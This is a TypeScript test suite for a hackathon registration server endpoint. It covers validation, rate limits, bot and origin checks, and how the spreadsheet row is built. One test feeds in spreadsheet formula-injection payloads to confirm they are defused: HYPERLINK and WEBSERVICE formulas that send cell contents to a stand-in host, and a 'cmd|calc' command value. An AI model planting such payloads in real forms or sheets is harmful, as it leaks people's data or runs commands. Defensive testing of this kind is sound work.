// Tests for the registration server step. Run with: npm test (Node 24).
// Every attack from the security review is here, plus the normal path.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { handle, MAX_PER_WINDOW, type Deps } from '../api/register.ts';
import { validate, safeCell, clean, teamKey, COLUMNS } from '../src/lib/registration.ts';

const OPEN = new Date('2026-12-26T10:00:00+05:30');
const FLOW = 'https://flow.example/trigger?sig=secret';

function person(i: number, extra: Record<string, unknown> = {}) {
  return { name: `Test Person ${i}`, email: `p${i}@example.com`, phone: `98765432${10 + i}`, course: 'BTech CSE', year: '2nd year', diet: 'Veg', ...extra };
}
function good(over: Record<string, unknown> = {}) {
  return {
    turnstileToken: 'token-ok',
    website: '',
    team: { name: 'Night Owls', size: '3', category: 'Inclusive Bharat', fromUai: 'No', university: 'Example Institute', city: 'Pune', food: 'Yes' },
    people: [person(1), person(2), person(3)],
    heardFrom: 'Instagram',
    consent: { shareDetails: true },
    ...over,
  };
}
function deps(over: Partial<Deps> & { env?: Record<string, string> } = {}) {
  const sent: unknown[] = [];
  const d: Deps & { sent: unknown[] } = {
    env: { REGISTER_FLOW_URL: FLOW, TURNSTILE_SECRET_KEY: 'ts-secret', VERCEL_ENV: 'production', ...(over.env ?? {}) },
    now: () => OPEN,
    hits: new Map(),
    leaders: new Map(),
    later: () => {},
    sent,
    fetch: (async (url: string, init: RequestInit) => {
      if (String(url).includes('turnstile')) {
        const token = new URLSearchParams(String(init.body)).get('response');
        return new Response(JSON.stringify({ success: token === 'token-ok' }));
      }
      sent.push(JSON.parse(String(init.body)));
      return new Response('{"ok":true}', { status: 200 });
    }) as typeof fetch,
    ...over,
  } as Deps & { sent: unknown[] };
  return d;
}
function req(body: unknown, headers: Record<string, string> = {}) {
  const raw = typeof body === 'string' ? body : JSON.stringify(body);
  return new Request('https://hawkathon.example/api/register', {
    method: 'POST',
    headers: { 'content-type': 'application/json', host: 'hawkathon.example', origin: 'https://hawkathon.example', 'x-forwarded-for': '1.2.3.4', ...headers },
    body: raw,
  });
}

test('a normal team registers and the flow gets a clean 14-column row', async () => {
  const d = deps();
  const res = await handle(req(good()), d);
  const out = await res.json();
  assert.equal(res.status, 200);
  assert.match(out.teamId, /^HK2-[2-9A-HJ-NP-Z]{6}$/);
  assert.equal(d.sent.length, 1);
  const row = d.sent[0] as Record<string, string>;
  assert.deepEqual(Object.keys(row), [...COLUMNS]);
  assert.equal(row.teamId, out.teamId);                 // ID made on the server
  assert.equal(row.submittedAt, '26 Dec 2026, 10:00 am'); // time from the server clock
  assert.equal(row.college, 'Example Institute, Pune');
  assert.equal(row.consent, 'Yes: all members agreed to share their details');
  assert.equal(row.category, 'Inclusive Bharat');
  assert.equal(row.food, 'Yes (Veg 3)');
  assert.equal(row.members.split('\n').length, 3);
});

test('the short form keeps the Excel schema and stores only teammates’ names', async () => {
  const d = deps();
  const { food: _food, ...team } = good().team;
  const payload = good({
    version: 2,
    team,
    people: [person(1), { name: 'Second Person' }, { name: 'Third Person', email: 'unused@example.com' }],
    heardFrom: '',
  });
  assert.equal((await handle(req(payload), d)).status, 200);
  const row = d.sent[0] as Record<string, string>;
  assert.deepEqual(Object.keys(row), [...COLUMNS]);
  assert.equal(row.leaderEmail, 'p1@example.com');
  assert.deepEqual(row.members.split('\n').slice(1), ['2. Second Person', '3. Third Person']);
  assert.equal(row.food, 'At finalist confirmation');
});

test('the flow link is never in the response', async () => {
  const res = await handle(req(good()), deps());
  assert.ok(!(await res.text()).includes('sig=secret'));
});

test('spreadsheet formulas are defused in every field', async () => {
  const d = deps();
  const evil = good({
    team: { name: '=HYPERLINK("http://x/?"&J2,"Open")', size: '2', category: 'Inclusive Bharat', fromUai: 'No', university: '=WEBSERVICE("http://x/"&I2)', city: '+Pune', food: 'No' },
    people: [person(1, { name: '@SUM(9*9) Ravi', course: '-2+3' }), person(2, { name: '＝cmd|calc' })],
  });
  const res = await handle(req(evil), d);
  assert.equal(res.status, 200);
  const row = d.sent[0] as Record<string, string>;
  for (const k of COLUMNS) assert.ok(!/^[=+\-@＝＋－＠]/.test(row[k]), `${k} still starts with a formula character: ${row[k]}`);
  assert.equal(row.teamName, `'=HYPERLINK("http://x/?"&J2,"Open")`);
  assert.equal(row.college, `'=WEBSERVICE("http://x/"&I2), +Pune`);
  assert.ok(row.members.includes('/calc'), 'the "|" inside a name is replaced so it cannot fake a new column');
});

test('outside the registration window is refused, whatever the device clock says', async () => {
  const before = await handle(req(good()), deps({ now: () => new Date('2026-12-25T23:59:59+05:30') }));
  const after = await handle(req(good()), deps({ now: () => new Date('2027-01-22T00:00:30+05:30') }));
  assert.equal(before.status, 403);
  assert.match((await before.json()).error, /26 December/);
  assert.equal(after.status, 403);
  const firstMinute = await handle(req(good()), deps({ now: () => new Date('2026-12-26T00:00:00+05:30') }));
  assert.equal(firstMinute.status, 200);
  const lastMinute = await handle(req(good()), deps({ now: () => new Date('2027-01-21T23:59:00+05:30') }));
  assert.equal(lastMinute.status, 200);
});

test('bots without a valid human check are refused', async () => {
  assert.equal((await handle(req(good({ turnstileToken: 'forged' })), deps())).status, 403);
  assert.equal((await handle(req(good({ turnstileToken: undefined })), deps())).status, 403);
});

test('production refuses to run without the human check configured', async () => {
  const res = await handle(req(good()), deps({ env: { TURNSTILE_SECRET_KEY: '' } as Record<string, string> }));
  assert.equal(res.status, 503);
});

test('honeypot filled means refused', async () => {
  assert.equal((await handle(req(good({ website: 'http://spam' })), deps())).status, 400);
});

test('a busy campus network is not blocked, but a flood from one network is cut off', async () => {
  const d = deps();
  const codes: number[] = [];
  for (let i = 0; i < MAX_PER_WINDOW + 5; i++) {
    const b = good({ team: { ...good().team, name: `Team ${i}` }, people: [person(10 * i + 1), person(10 * i + 2), person(10 * i + 3)] });
    codes.push((await handle(req(b), d)).status);
  }
  assert.ok(codes.slice(0, MAX_PER_WINDOW).every((c) => c === 200), 'first 60 teams from one Wi-Fi all register');
  assert.ok(codes.slice(MAX_PER_WINDOW).every((c) => c === 429));
  assert.equal(d.sent.length, MAX_PER_WINDOW);
});

test('the same team leader cannot register again within minutes', async () => {
  const d = deps();
  assert.equal((await handle(req(good()), d)).status, 200);
  assert.equal((await handle(req(good(), { 'x-forwarded-for': '5.6.7.8' }), d)).status, 409);
});

test('oversized, malformed and wrong-type requests are refused', async () => {
  const big = good({ team: { ...good().team, name: 'A'.repeat(20000) } });
  assert.equal((await handle(req(big), deps())).status, 413);
  assert.equal((await handle(req('{not json'), deps())).status, 400);
  assert.equal((await handle(req('[1,2,3]'), deps())).status, 400);
  assert.equal((await handle(req(good(), { 'content-type': 'text/plain' }), deps())).status, 415);
  assert.equal((await handle(new Request('https://hawkathon.example/api/register'), deps())).status, 405);
});

test('requests from another website are refused', async () => {
  assert.equal((await handle(req(good(), { origin: 'https://evil.example' }), deps())).status, 403);
});

test('field rules: sizes, allowed values, formats, duplicates, consent', () => {
  const bad = (over: Record<string, unknown>) => validate(good(over), OPEN);
  const status = (r: ReturnType<typeof validate>) => ('status' in r ? r.status : 200);
  assert.equal(status(bad({ team: { ...good().team, size: '99' } })), 400);
  assert.equal(status(bad({ team: { ...good().team, size: '1' } })), 400);
  assert.equal(status(bad({ team: { ...good().team, category: 'anything' } })), 400);
  assert.equal(status(bad({ team: { ...good().team, category: 'Not sure yet' } })), 400, '"Not sure yet" is no longer an option');
  assert.equal(status(bad({ team: { ...good().team, category: 'Physical AI' } })), 400, 'old categories are refused');
  for (const theme of ['Inclusive Bharat', 'Safe Bharat', 'Smarter Bharat']) assert.equal(status(bad({ team: { ...good().team, category: theme } })), 200, theme);
  assert.equal(status(bad({ team: { ...good().team, name: 'x'.repeat(41) } })), 400);
  assert.equal(status(bad({ people: [person(1), person(2)] })), 400); // 3 declared, 2 given
  assert.equal(status(bad({ people: [person(1, { email: 'not-an-email' }), person(2), person(3)] })), 400);
  assert.equal(status(bad({ people: [person(1, { phone: '123' }), person(2), person(3)] })), 400);
  assert.equal(status(bad({ people: [person(1, { year: '9th year' }), person(2), person(3)] })), 400);
  assert.equal(status(bad({ people: [person(1, { diet: 'Pizza' }), person(2), person(3)] })), 400);
  assert.equal(status(bad({ people: [person(1, { diet: 'Non-veg' }), person(2), person(3)] })), 400);
  assert.equal(status(bad({ people: [person(1, { diet: 'Jain' }), person(2), person(3)] })), 200);
  assert.equal(status(bad({ people: [person(1), person(2, { email: 'P1@example.com' }), person(3)] })), 400);
  assert.equal(status(bad({ people: [person(1), person(2, { phone: '+91' + person(1).phone }), person(3)] })), 400);
  assert.equal(status(bad({ people: [person(1, { name: '12345' }), person(2), person(3)] })), 400);
  assert.equal(status(bad({ heardFrom: '=1+1' })), 400);
  assert.equal(status(bad({ consent: { shareDetails: false } })), 400);
  assert.equal(status(bad({ consent: { shareDetails: 'true' } })), 400);
  assert.equal(status(bad({ team: { ...good().team, university: '' } })), 400);
  assert.equal(status(bad({ team: { ...good().team, city: '' } })), 400);
  const campus = bad({ team: { ...good().team, fromUai: 'Yes', city: 'Karjat' } });
  assert.equal('row' in campus && campus.row.college, 'Universal AI University, Karjat');
  assert.equal(status(bad({ team: { ...good().team, extra: 'ignored' }, unknownField: 'x' })), 200); // extras are ignored, never stored
});

test('clean() strips control and invisible characters and line breaks', () => {
  assert.equal(clean('  Ravi\n​Kumar\t|x  '), 'Ravi Kumar /x');
  assert.equal(clean(42), '');
  assert.equal(safeCell('-5'), "'-5");
  assert.equal(safeCell('Ravi'), 'Ravi');
});

test('team names: capitals, spaces and punctuation do not make a name different', () => {
  assert.equal(teamKey('Night Owls'), teamKey('  night   OWLS '));
  assert.equal(teamKey('Night Owls'), teamKey('Night-Owls!'));
  assert.equal(teamKey('Night Owls'), teamKey('NightOwls'));
  assert.notEqual(teamKey('Night Owls'), teamKey('Night Owls 2'));
  assert.equal(teamKey('टीम हॉक'), teamKey('टीम  हॉक'), 'works for other scripts too');
  const status = (r: ReturnType<typeof validate>) => ('status' in r ? r.status : 200);
  assert.equal(status(validate(good({ team: { ...good().team, name: '!!' } }), OPEN)), 400, 'a name with no letters or numbers is refused');
});

test('direct path (no store): a team name that is already taken is refused, with the field named', async () => {
  const d = deps();
  assert.equal((await handle(req(good()), d)).status, 200);
  const other = good({ people: [person(11), person(12), person(13)], team: { ...good().team, name: 'NIGHT-owls!!' } });
  const res = await handle(req(other, { 'x-forwarded-for': '9.9.9.9' }), d);
  const out = await res.json();
  assert.equal(res.status, 409);
  assert.equal(out.field, 'teamName');
  assert.match(out.error, /choose a different team name/i);
  assert.equal(d.sent.length, 1, 'nothing extra reached the flow');
});
